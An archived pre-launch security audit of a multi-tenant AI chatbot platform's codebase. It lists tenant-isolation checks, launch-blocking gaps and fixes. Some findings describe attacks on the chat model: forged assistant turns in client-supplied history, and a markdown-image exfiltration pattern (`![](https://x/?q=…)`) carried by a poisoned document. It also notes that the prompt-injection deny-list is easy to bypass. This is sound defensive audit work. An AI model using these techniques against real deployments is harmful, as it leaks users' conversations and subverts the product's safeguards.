# Base code, architecture & security — relluma (new wasil base)

> **Archived 2026-12-15 (#843).** Historical record of the 2026-11-29 pre-launch audit. Replaced by: open findings as GitHub issues, the security register [docs/audit/07-security-register.md](../../audit/07-security-register.md) and the decisions log [docs/DECISIONS.md](../../DECISIONS.md).

**Summary**

- Tenant isolation is the strongest part. Every org-scoped route sits under `/api/organizations/:id/...` and is guarded by `enforceMembership` or `enforceOrganizationPermission(id)`. Handlers re-check `agentId` against `workspaceId`, and every SQL statement I read filters by `workspace_id` (plus `agent_id` where it applies). **No cross-tenant IDOR found.** SSRF guard, secrets vault, job claiming and webhook dedup are also solid.
- It is **not production-grade yet.** The blockers are: production can boot with fake AI and without the secrets key; public visitors can forge chat history and blow the token ceiling; rate limits are in-memory per instance; there is no CSP or security headers; and nothing type-checks (`ignoreBuildErrors: true`, no `tsc` step in CI).
- **Arabic-first gap in the core.** FTS is hard-coded to `to_tsvector('english')`, there is no `ar` locale, and there is no Arabic normalisation. Hybrid retrieval is weak for Arabic until this is fixed.
- **Ops gaps.** Heavy ingestion runs inside API requests, the worker has no health check and can hang, aborted streams are never billed, there is no retention or export path, and org deletion leaves S3 objects behind.
- **Rebrand and drift.** 186 "relluma" and 234 "turbostarter" strings remain, and some are crypto constants. The repo is 15 upstream commits behind (1.10.1 vs sway's 1.10.2) and has no `upstream` remote. apps/mobile, `es` and the template marketing are still present. Several THREAT_MODEL/SECURITY/QUALITY_GATES claims are not true in code (see the last table).

Two sub-audits fed this file: the RAG/worker/widget path, and tests/CI/perf/drift/leftovers. I spot-checked key claims. Anything I could not confirm is marked _unverified_. All paths are relative to `C:\Users\basem\Desktop\Dev\relluma`.

## 1. Tenant isolation (what holds)

| Area            | Evidence                                                                                                                                                                                                                                                                         | Verdict                                         |
| --------------- | -------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ----------------------------------------------- |
| Route mounting  | `packages/api/src/modules/organization/router.ts:162-165` mounts abuse/audit/secrets/agents under `/:id`. Agents mounts `/:agentId/{sources,chat,tools}` (`agents/router.ts:1350-1352`)                                                                                          | OK                                              |
| Guards          | Every handler in agents, knowledge, chat, tools, audit and abuse starts with `enforceMembership` or `enforceOrganizationPermission({organizationId: c.req.param("id")})` (grep of all routers)                                                                                   | OK                                              |
| Agent ownership | `assertAgentInWorkspace(workspaceId, agentId)` in knowledge/tools; `and(eq(agent.id),eq(agent.workspaceId))` in agents (`agents/router.ts:566,936`) and chat (`chat/service.ts:111`)                                                                                             | OK                                              |
| Vector/FTS SQL  | Both CTEs filter `workspace_id` and `agent_id` (`knowledge/vector-store.ts:100-143`)                                                                                                                                                                                             | OK                                              |
| Public widget   | Agent resolved by id/slug + `status=active`. Conversation auth is an HMAC visitor token (`widget/router.ts:192-199`). POST checks Origin against a per-agent allowlist (`widget/router.ts:110-176`). Public serializer exposes no prompt or secrets (`widget/router.ts:282-296`) | OK, with gaps BASE-03/04/22                     |
| Admin           | `admin/router.ts:12-13` uses `enforceAuth` + `enforceAdmin`                                                                                                                                                                                                                      | OK                                              |
| Billing         | `billing/router.ts:28-60` checks the reference id via org permission. Webhooks are delegated to the provider handler                                                                                                                                                             | OK (Stripe/RevenueCat; Moyasar has to be added) |

## 2. Findings

### P0 — blocks launch

- **BASE-01 · P0 · Production env is not validated; the app degrades silently.**
  - `OPENAI_API_KEY` is optional (`packages/api/src/env.ts:18`). Without it, embeddings and chat fall back to deterministic stubs (`knowledge/embeddings.ts:178-183`, `chat/model-gateway.ts:303-308`).
  - `SECRETS_ENCRYPTION_KEY` is missing from every `.env.example`, and is only enforced when a secret is first used (`tools/secrets-vault.ts:26-34`).
  - `CHATWOOT_*` and `OTEL_*` vars are undocumented.
  - Fix: when `NODE_ENV=production`, fail at boot unless the AI key, the secrets key and the proxy provider are set. Document every var in one env template.
- **BASE-02 · P0 · Public visitors can forge conversation history.** On a new conversation, `priorHistory` is taken from client `messages` (`chat/service.ts:597-602`). That allows up to 49 × 8000-char turns, including fake assistant turns (`service.ts:61-65`, `widget/router.ts:46`). It breaks the documented 4,096 prompt-token ceiling and lets a visitor plant "assistant said" content. Fix: on public routes, ignore client history. Use DB history only and accept only the last user message.
- **BASE-03 · P0 · Rate limits are per process.** Limits live in an in-process `Map` (`abuse/rate-limiter.ts:49-50,221`) and reset on every deploy or replica. When no client IP is resolved, the IP limit is skipped (`abuse/service.ts:318`, `rate-limiter.ts:349`). Better Auth has no `rateLimit` storage configured either (`packages/auth/src/server.ts`), so its default in-memory store is used. On a public widget, that means spend drain and brute-force. Fix: put the limiter and the Better Auth `rateLimit.storage` on Postgres (or Redis), and require `TRUSTED_PROXY_PROVIDER` in production.

### P1 — fix before launch

- **BASE-04 · P1 · Anonymous sign-in is always on.** `anonymous()` is registered unconditionally (`packages/auth/src/server.ts:173-175`). `NEXT_PUBLIC_AUTH_ANONYMOUS` only hides the button (`apps/web/src/config/auth.ts:13`). Anyone can POST `/api/auth/sign-in/anonymous`, skip email verification, create an org and agents, and spend AI. Fix: register the plugin only when the flag is on (default off).
- **BASE-05 · P1 · No security headers or CSP.**
  - `apps/web/next.config.ts` has no `headers()`, and `apps/web/src/proxy.ts` only does i18n. There is no HSTS, CSP, frame-ancestors or nosniff.
  - The hosted chat page renders model markdown.
  - Fix: port the nonce CSP from wasil (`src/proxy.ts:35-75`) and the header set from `next.config.ts:8-61`. Allow framing only on the hosted chat route.
- **BASE-06 · P1 · Nothing type-checks.**
  - `typescript: { ignoreBuildErrors: true }` (`apps/web/next.config.ts`) relies on "a separate CI task" that does not exist.
  - tests.yml runs format, lint and test only; there is no `typecheck` turbo task.
  - QUALITY_GATES Gate 3 is therefore false.
  - Fix: add a turbo `typecheck` task (`tsc --noEmit`) and a CI step, then fix the errors.
- **BASE-07 · P1 · FTS is English-only.**
  - `to_tsvector('english', content)` is a generated column (`packages/db/src/schema/knowledge.ts:106-107`), queried with `plainto_tsquery('english', …)` (`knowledge/vector-store.ts:100,106`).
  - English stemming and stopwords are wrong for Arabic, and there is no normalisation of alef/ya/ta-marbuta/tashkeel/tatweel.
  - Fix: add a migration to the `simple` config over an Arabic-normalised text column, plus a query-side normaliser. Add an Arabic retrieval eval set.
- **BASE-08 · P1 · Aborted or errored streams are never metered.** Cost is written only in `streamText.onFinish` (`chat/model-gateway.ts:102-126` → `service.ts:1057-1131`). The client abort signal is wired (`widget/router.ts:495`), and `donePromise` can hang. Fix: record partial usage in `onAbort`/`onError` and always resolve.
- **BASE-09 · P1 · Heavy ingestion runs in API request handlers.** This covers `/crawl` (up to 50 pages × 10s), `/inline`, `/:sourceId/process` and `/resync` (`knowledge/router.ts:264-381,743,786,873`), plus `/migrate-embeddings`, which loads every chunk into memory (`knowledge/embedding-migration.ts:81-142`). Fix: enqueue an `ingestion_job`, return 202, and let the worker do the work.
- **BASE-10 · P1 · Chunker emits oversized chunks.** A paragraph over `targetChars` is flushed unsplit (`knowledge/chunker.ts:84-88`). One such chunk exceeds the embedding input limit and fails the whole document. Fix: split any buffer over target before `flush()`, and add a unit test.
- **BASE-11 · P1 · PDF parse cannot be killed.** `Promise.race` timeout leaves pdf.js running, and `maxPages` is applied only after every page is extracted (`knowledge/parser.ts:505-543`). Fix: parse in a worker_thread with a hard kill, and pass the page limit to pdf.js. Docling (#45) is the longer-term path.
- **BASE-12 · P1 · Worker can hang and is unobservable.**
  - When RSS exceeds 512MB it loops forever without exiting (`apps/worker/src/index.ts:214-222`).
  - There is no liveness endpoint or Docker HEALTHCHECK.
  - SIGTERM has no drain deadline, the pool is not closed, and there is no `unhandledRejection` handler (`cli.ts:6-14`).
  - Fix: exit(1) on memory pressure, add a heartbeat and HEALTHCHECK, and add a bounded drain.
- **BASE-13 · P1 · Filtered HNSW loses recall.** There is one global HNSW index (`db/src/schema/knowledge.ts:114`), and searches post-filter by tenant. There is no `hnsw.iterative_scan` or `ef_search`, so small tenants in a big index get short or empty results. This also makes the "pre-filtering" docs claim false. Fix: `SET LOCAL hnsw.iterative_scan = relaxed_order` plus `ef_search`, and test recall with a large neighbour tenant.
- **BASE-14 · P1 · Conversation reads are unbounded.** `getEnrichedConversationMessages` loads every message, then slices in JS (`chat/service.ts:223-235`). It is called on every widget poll (`widget/router.ts:433`). Per-attachment `getSignedUrl` calls run serially (`service.ts:292-296`). Fix: apply the cursor and limit in SQL, add a composite index `message(conversation_id, created_at, id)`, and use `Promise.all`.
- **BASE-15 · P1 · Data lifecycle is missing (PDPL).**
  - Org deletion cascades DB rows but does not delete S3 objects: sources, attachments, logos (`packages/auth/src/hooks/organization/delete.ts`).
  - There is no retention job (#52) and no export (#55).
  - Source delete fires an unawaited-failure S3 DELETE (`knowledge/router.ts:940-952`).
  - Fix: add a tenant-purge job in the worker (S3 prefix `${workspaceId}/`), a retention cron, and an export endpoint.
- **BASE-16 · P1 · Escalation uses one global Chatwoot account.** `CHATWOOT_*` are single env vars, so every tenant's handoff lands in one inbox (`escalation/chatwoot-adapter.ts`). The unsubscribe token falls back to `BETTER_AUTH_SECRET` (`escalation/webhook.ts:70`). Fix: wasil's built-in inbox replaces this. Keep Chatwoot as an optional per-tenant integration with per-tenant credentials.
- **BASE-17 · P1 · Markdown link/image policy unset.** `Streamdown` runs with default props (`apps/web/src/modules/agents/components/hosted-chat-view.tsx:478`, `playground-view.tsx:305`). If remote images are allowed, a poisoned document can exfiltrate chat via `![](https://x/?q=…)`. The default is _unverified_. Fix: set explicit link/image prefix allowlists, `rel="noopener noreferrer"`, and no remote images.
- **BASE-18 · P1 · Upstream drift.**
  - 15 upstream commits are missing; the last one merged is b42cfd95. The 38 affected files include `db/src/server.ts` `idle_timeout` (#265), `web/src/lib/api/server.ts` next-action header (#264), the deprecated `gpt-4.1-nano` (`ai/router.ts:37`, `model-gateway.ts:27`), nodemailer and other security bumps, and the hydration/sidebar fixes.
  - There is no `upstream` remote, and the catalog lags (turbo 2.11.2 vs 2.11.10, zod 4.5.4 vs 4.6.6).
  - Fix: add the remote and merge upstream before the rebrand. Expect conflicts in marketing, i18n, auth server and api index.
- **BASE-19 · P1 · Template leftovers.**
  - apps/mobile and packages/*/mobile. The API depends on `@workspace/billing-mobile` (`api/src/env.ts:5`, `billing/router.ts:5,144`). The `expo()` plugin and `turbostarter://`/`chrome-extension://` trusted origins remain (`auth/src/lib/utils.ts:13-21`).
  - The `es` locale (`i18n/src/config.ts:8`) plus 7 JSON files and 5 cms `es.mdx`.
  - `appName: "TurboStarter"`, `cookiePrefix: "turbostarter"`, anonymous domain `turbostarter.dev` (`auth/src/server.ts`), and `SEED_PASSWORD` default `Pa$$w0rd` (`auth/src/env.ts`).
  - docker-compose project/db/user `turbostarter`/`core`.
  - Fake testimonials (`(marketing)/page.tsx:20`) and template legal text (P0 for launch, owned by marketing/legal).
  - Fix: run the foundation issues below.
- **BASE-20 · P1 · Brand strings that are crypto constants.** `KEY_INFO`/`KEY_SALT` in `tools/secrets-vault.ts:13-14`, `relluma-audit-v1:` in `audit/service.ts:141` and `db/migrations/0022_phase_3_slice_1.sql:42,119`, and the widget global/storage keys in `apps/web/public/widget.js`. Renaming them breaks decryption, audit verification and embed snippets. Fix: rename only on a fresh DB, changing service and migration together; otherwise keep them as versioned ids.
- **BASE-21 · P1 · CI is not ready for the wasil repo.**
  - Workflows target relluma, and mobile workflows need EXPO_TOKEN.
  - Web e2e runs only with a label.
  - There is no dependency-audit job (only renovate.json), even though SECURITY.md says "pnpm audit + Dependabot enforced".
  - The Ragas nightly spends OpenAI money.
  - Fix: set up a wasil CI with format, lint, typecheck, test (pgvector service) and build on every PR; e2e on main; a report-only audit job (port wasil `.github/workflows/advisories.yml`).
- **BASE-22 · P1 · Ingestion scheduling and tools are not wired.**
  - `syncSchedule` (hourly/daily/weekly) is stored but no scheduler runs it.
  - Tools/HTTP actions are invoked only from tools/router, never from chat. There are no chat→`tools/executor` calls, so there are no "AI actions" for parity.
  - The MCP client is a bare `tools/call` POST with no initialize handshake, and it rejects SSE responses (`tools/executor.ts:195-260`).
  - Fix: add a worker cron for schedules, wire tools into `streamText` with the approval gate, and use a spec-compliant MCP client.

### P2 — later

- **BASE-23 · Visitor token weaknesses.**
  - The token has no expiry and is keyed with `BETTER_AUTH_SECRET` (`chat/service.ts:134-162`).
  - The widget sets `origin:"*"`, and Origin is spoofable by non-browsers.
  - Agent slug lookup without a workspace returns 409 when two tenants share a slug (`widget/router.ts:342-361`), so one tenant can break another's slug-only URL.
  - Fix: HKDF a separate key and add `exp`; always route by workspace slug.
- **BASE-24 · Audit log is tamper-evident only against naive edits.** The chain is unkeyed SHA-256 (`audit/service.ts:141`), there is no DB trigger blocking UPDATE/DELETE, and rows cascade on org delete (`db/src/schema/operations.ts:32-34`). Fix: use HMAC with a server key, add a revoke-update trigger, and export to WORM storage.
- **BASE-25 · Tool approval gaps.** Any member can invoke a tool (`tools/router.ts:810-815`), and a requester with `agent:tools` can approve their own invocation (no self-approval check, `tools/executor.ts`). Fix: block self-approval and require `agent:tools` to invoke.
- **BASE-26 · Metering edge cases.**
  - Unknown models are billed at gpt-4o-mini rates (`model-gateway.ts:53-56`).
  - The 250ms rewrite timeout bills without recording (`model-gateway.ts:281`).
  - Embedding migration loses its cost event on conflict (`embedding-migration.ts:102-175`).
  - Retrieval mixes embedding models across sources (`retrieval/retrieval-service.ts:78-110`).
  - Fix: use a model allowlist with prices, record cost outside the transaction, and filter by `embedding_model`.
- **BASE-27 · Ingestion jobs are not idempotent.**
  - `idempotencyKey` contains `Date.now()` and has no unique index (`indexer.ts:686`, `knowledge/router.ts:481`).
  - The source-limit checks are racy.
  - There is no backoff or `next_attempt_at`, and the 15-minute reaper without a heartbeat can double-process (`apps/worker/src/index.ts:13,39-120`).
  - Fix: add a partial unique index on active jobs per source, a heartbeat, and exponential backoff.
- **BASE-28 · Refusal guard and eval.**
  - The injection deny-list regexes are trivially bypassed, and they scan the whole history, so one trip refuses the rest of the session (`chat/refusal-guard.ts:6-12`).
  - The real threshold is 0.25, not the documented 0.65.
  - The "Ragas" evaluator is lexical overlap, not an LLM judge (`evaluations/ragas-evaluator.ts:183-230`).
  - Fix: check only the latest turn, score with an LLM judge, and add an Arabic golden set.
- **BASE-29 · Unbounded lists.** Agents, versions/releases, domains and sources (`agents/router.ts:230,576,582,976`; `knowledge/router.ts:105`) have no pagination. Embedding upserts run one UPDATE per chunk (`vector-store.ts:54-65`), and release-gate retrieval is serial (`agents/router.ts:812`). Fix: cursor pagination or entitlement caps, and batch the UPDATE.
- **BASE-30 · Smaller items.**
  - GET `/api/escalation/unsubscribe/:id` mutates state, so link scanners unsubscribe users (`escalation/webhook.ts:140`).
  - The Chatwoot signature is computed over the body only; it may not match Chatwoot's `timestamp.body` scheme (_unverified_) (`chatwoot-adapter.ts:437`).
  - 2FA is not enforced for owners.
  - The 5-minute `cookieCache` keeps revoked sessions alive briefly. Since narrowed to ordinary reads: writes, exports and key pages check the session in the database (see [SECURITY.md](../../../SECURITY.md), section 3).
  - The worker image runs `tsx` with devDeps (`apps/worker/Dockerfile`).
  - `images.unsplash.com` is allowed.
- **BASE-31 · Tests are thin per module.** There are 28 test files: 12 unit, 13 integration (real pgvector/S3) and 3 Playwright specs. 16 of 17 API modules have no colocated tests; coverage comes from big phase-slice files (e.g. `api/src/test/phase-3-slice-1.test.ts`, 1959 lines). There are no direct tests for admin, organization or billing, and no coverage threshold. Fix: add focused unit tests for the rate limiter, vault, safe-http, chunker, refusal guard and audit chain, plus a tenancy matrix test per router.

### What is solid (keep)

- `core/safe-http.ts`:
  - Full private-range blocking across IPv4/IPv6, mapped, NAT64, 6to4 and Teredo.
  - IP pinning through `lookup`; every redirect is re-validated.
  - Byte caps, a total deadline and no auto-decompress.
  - Minor gap: no port restriction.
- Crawler: same-origin only, depth 2, 50 pages, robots.txt, 2MB per page.
- Parser: 25MB input cap, no zip libs.
- HTTP actions: HTTPS only, allowlisted host, no redirects, 256KB cap.
- Vault: AES-256-GCM, random IV, AAD bound to workspace and secret, HKDF.
- Prompt builder: XML-escapes chunks.
- Attachments: magic-byte sniffing, 5MB cap.
- Metering uses provider-reported tokens.
- Worker claims jobs with `FOR UPDATE SKIP LOCKED`, swaps chunks atomically and dedups embeddings by content hash.
- Chatwoot webhook: HMAC + timingSafeEqual + skew window + `webhook_delivery` unique dedup.
- Migrations: 24, ordered, journaled (`packages/db/migrations/meta/_journal.json`, 0000–0023), with snapshots.
- Cascades: 50 FKs cascade, 14 set-null.
- Indexes: 55, covering hot paths.
- pgvector: 1536-dim HNSW + GIN FTS.

## 3. Docs claims the code does not meet

| Doc claim                                                                                     | Reality                                                                                             |
| --------------------------------------------------------------------------------------------- | --------------------------------------------------------------------------------------------------- |
| THREAT_MODEL LLM02 / SECURITY 4.3: "PII redaction before output streaming"                    | No output redaction exists; `redact` appears only in traces and tools                               |
| THREAT_MODEL LLM08, 3.4 / SECURITY 4.4: "pre-filtering before distance"                       | Global HNSW with a WHERE clause is post-filtering (BASE-13)                                         |
| THREAT_MODEL LLM09 / QUALITY_GATES: "refuse below 0.65"                                       | `minDenseScore` defaults to 0.25 (`chat/refusal-guard.ts:36`)                                       |
| THREAT_MODEL LLM04 / SECURITY 4.2: "ingestion scanning for override patterns, zero-font text" | No ingestion scan exists; only the chat-side regex deny-list                                        |
| THREAT_MODEL 3.3: "decompression ratio 20:1, S3 Content-Disposition: attachment + nosniff"    | No ratio check is needed (no zip formats). No Content-Disposition/nosniff found in storage          |
| THREAT_MODEL 3.5: "MCP servers in isolated containers"                                        | MCP is an outbound HTTP POST through safe-http; there are no containers                             |
| THREAT_MODEL LLM05: "iframe / Shadow DOM, sanitized rendering"                                | Widget is Shadow DOM + textContent (true). Hosted page link/image policy is unset (BASE-17)         |
| SECURITY 1: "Qdrant" vector filters; BACKUP doc and issue #50 mention Qdrant                  | The stack is pgvector; the docs are stale                                                           |
| SECURITY 4.1: "dual-model sanitization"                                                       | Not present                                                                                         |
| SECURITY 7: "pnpm audit + Dependabot enforced in CI"                                          | Only `renovate.json`; no audit step                                                                 |
| QUALITY_GATES Gate 3 `tsc --noEmit`                                                           | Not run anywhere; web build ignores type errors (BASE-06)                                           |
| QUALITY_GATES: 4,096 prompt-token ceiling                                                     | Client-supplied history allows ~100k tokens (BASE-02)                                               |
| QUALITY_GATES: Langfuse trace export, 10k-query bleed test, latency p95 gates                 | Not implemented: OTEL only, no Langfuse (#49); no load test (#53); canary tests exist but are small |

## 4. Open relluma issues → status in code

| Issue                                                     | Status in code                                         | Carry to wasil?                                                   |
| --------------------------------------------------------- | ------------------------------------------------------ | ----------------------------------------------------------------- |
| #45 Docling                                               | Absent; unpdf/pdf.js in-process                        | Fold into BASE-11 (P2 after the worker_thread fix)                |
| #49 Langfuse/OTEL                                         | OTEL spans exist (`otel.ts`); no collector or Langfuse | P2                                                                |
| #50 Backup drill                                          | Doc only; mentions Qdrant                              | P1 (launch epic)                                                  |
| #51 Staging/CI promotion                                  | publish-web to Vercel only; no staging                 | P1 (BASE-21)                                                      |
| #52 Retention cron, #55 export/deletion                   | Absent                                                 | P1 (BASE-15)                                                      |
| #53 Load testing                                          | Absent                                                 | P1 before public launch                                           |
| #54 a11y + security audit pass                            | Absent                                                 | P1 (M3)                                                           |
| #56 SSO, #57 custom roles                                 | Absent; static 3 roles (`auth/src/rbac/roles.ts`)      | P2                                                                |
| #58–#61 multi-region, designer, social/voice, agentic RAG | Absent                                                 | Social replaced by the WhatsApp scope; the rest are P2 or dropped |
| MK-01..09 marketing                                       | Template                                               | Owned by the marketing/brand audits                               |

## Not verified

- Streamdown defaults, Chatwoot's signing format, and the worker Dockerfile's corepack-as-non-root behaviour (node_modules not installed, nothing run).
- Whether the deterministic Ragas run passes its thresholds.
- Whether anything newer than 1.10.2 exists upstream (upstream refs not fetched).
- Whether S3 presign signs ContentLength.
- No tests, builds or typechecks were executed (read-only brief).
